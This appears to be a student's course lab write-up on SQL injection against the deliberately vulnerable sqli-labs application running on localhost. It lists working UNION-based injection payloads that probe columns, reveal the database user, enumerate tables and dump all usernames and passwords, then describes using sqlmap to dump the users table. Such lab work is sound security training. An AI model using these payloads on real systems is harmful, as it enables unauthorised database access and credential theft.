# Assignment Overview

For this assignment, we reviewed SQLi through sqli-labs.

# Assignment Procedure
> We were exposed to basic SQLi in SEC260. We are going to review it some more in this class, as it is a very common method of exploitation!

## Prep

First, I checked that `mysqld` was configured on kali:

    sudo systemctl enable mysqld
    sudo systemctl start mysqld
    sudo mysql_secure_installation

<img width="556" height="177" alt="image" src="https://github.com/user-attachments/assets/4d4974de-7cec-41eb-a460-ee2dea59b03f" />

I cloned the sqli-labs-php git repository and edited the sql-connections/db-creds.inc:

<img width="805" height="253" alt="image" src="https://github.com/user-attachments/assets/4f326797-c4d7-4439-8bd6-e0145e763f91" />

<img width="1054" height="238" alt="image" src="https://github.com/user-attachments/assets/d9e78601-616f-4faf-abff-324165a06c3e" />

And I started the application!

<img width="1045" height="256" alt="image" src="https://github.com/user-attachments/assets/1f981fda-d449-4083-8c66-9329bdb416a4" />

<img width="618" height="506" alt="image" src="https://github.com/user-attachments/assets/526509f2-6b8f-47c1-a0a8-074f62413e49" />

<img width="1032" height="553" alt="image" src="https://github.com/user-attachments/assets/3876aa0c-2825-4e2f-93f8-ad94602bd404" />

I added error handling and a debug statement for the raw sql (/Less-1/index.php):

<img width="519" height="143" alt="image" src="https://github.com/user-attachments/assets/95dff06e-2b1d-4327-9dbb-47e800d73dd1" />

<img width="400" height="49" alt="image" src="https://github.com/user-attachments/assets/0e8729fe-baea-476d-b4f8-2f89cc19f52a" />

> by default, php8 will suppress many of the error messages!

## Lab Time!

### Display Login name and password for arbitrary user

    127.0.0.1:8090/Less-1?id=7
    raw_sql: SELECT * FROM users WHERE id='7' LIMIT 0,1

<img width="1539" height="649" alt="image" src="https://github.com/user-attachments/assets/0e6a1d5b-b226-4fd3-a012-e25ed7024e28" />

### Error condition when number of columns is exceeded

    127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,2--+

<img width="850" height="479" alt="image" src="https://github.com/user-attachments/assets/8f788ee4-b4f2-4ee1-9a3e-90e05bbd3450" />

### Union select that displays my own value for login name and password

    127.0.0.1:8090/Less-1?id=-1' UNION SELECT 1,"laura","password"--+
    raw_sql: SELECT * FROM users WHERE id='-1' UNION SELECT 1,"laura","password"--; LIMIT 0,1

<img width="813" height="475" alt="image" src="https://github.com/user-attachments/assets/619284a1-d5bc-494c-8197-8d0dbbe82dc9" />

### Union that displays the mysql user and database

    127.0.0.1:8090/Less-1?id=-1' UNION all SELECT 1,user(), database()--+
    raw_sql: SELECT * FROM users WHERE id='-1' UNION all SELECT 1,user(), database()--; LIMIT 0,1

<img width="1414" height="450" alt="image" src="https://github.com/user-attachments/assets/7e370da4-065b-4d65-b636-78386793d561" />

### Union that dumps all the tables in the current database

    127.0.0.1:8090/Less-1?id=-1' UNION all SELECT 1,GROUP_CONCAT(table_name, '<br>'),3 FROM information_schema.columns WHERE table_schema='security'--+
    raw_sql: SELECT * FROM users WHERE id='-1' UNION all SELECT 1,GROUP_CONCAT(table_name, '<br>'),3 FROM information_schema.columns WHERE table_schema='security'-- ' LIMIT 0,1

<img width="1446" height="930" alt="image" src="https://github.com/user-attachments/assets/a9da59b9-6b90-4ad3-a1ee-e3e4ee612877" />

### Union that dumps all the usernames and passwords

    127.0.0.1:8090/Less-1?id=-1' UNION all SELECT 1,GROUP_CONCAT(username, '<br>'),GROUP_CONCAT(password, '<br>') FROM users--+
    raw_sql: SELECT * FROM users WHERE id='-1' UNION all SELECT 1,GROUP_CONCAT(username, '<br>'),GROUP_CONCAT(password, '<br>') FROM users-- ' LIMIT 0,1

<img width="1292" height="1025" alt="image" src="https://github.com/user-attachments/assets/45d36af5-b8e1-47c3-9cf6-9d16f179f79e" />

### sqlmap
For the final part of this lab, I figured out how to run sqlmap against the vulnerable uri: http://127.0.0.1:8090/Less-1?id=1
- I ran sqlmap using medium difficulty and intermediate enumeration
- I dumped the contents of the users table in the security database

<img width="826" height="209" alt="image" src="https://github.com/user-attachments/assets/5fd061d9-0af4-4e92-aeb5-f11bf786bc7e" />

<img width="834" height="609" alt="image" src="https://github.com/user-attachments/assets/bfe9c429-a3f5-41d0-969b-fc7fdfd884e7" />

**this concludes my work for this lab!**

### Resources
* https://iritt.medium.com/sql-injection-tryhackme-walkthrough-46389798abf6
* https://www.w3schools.com/sql/sql_injection.asp
* https://portswigger.net/web-security/sql-injection/union-attacks
* https://www.geeksforgeeks.org/sql/mysql-group_concat-function/
* https://tib3rius.com/sqli.html
* https://manpages.org/sqlmap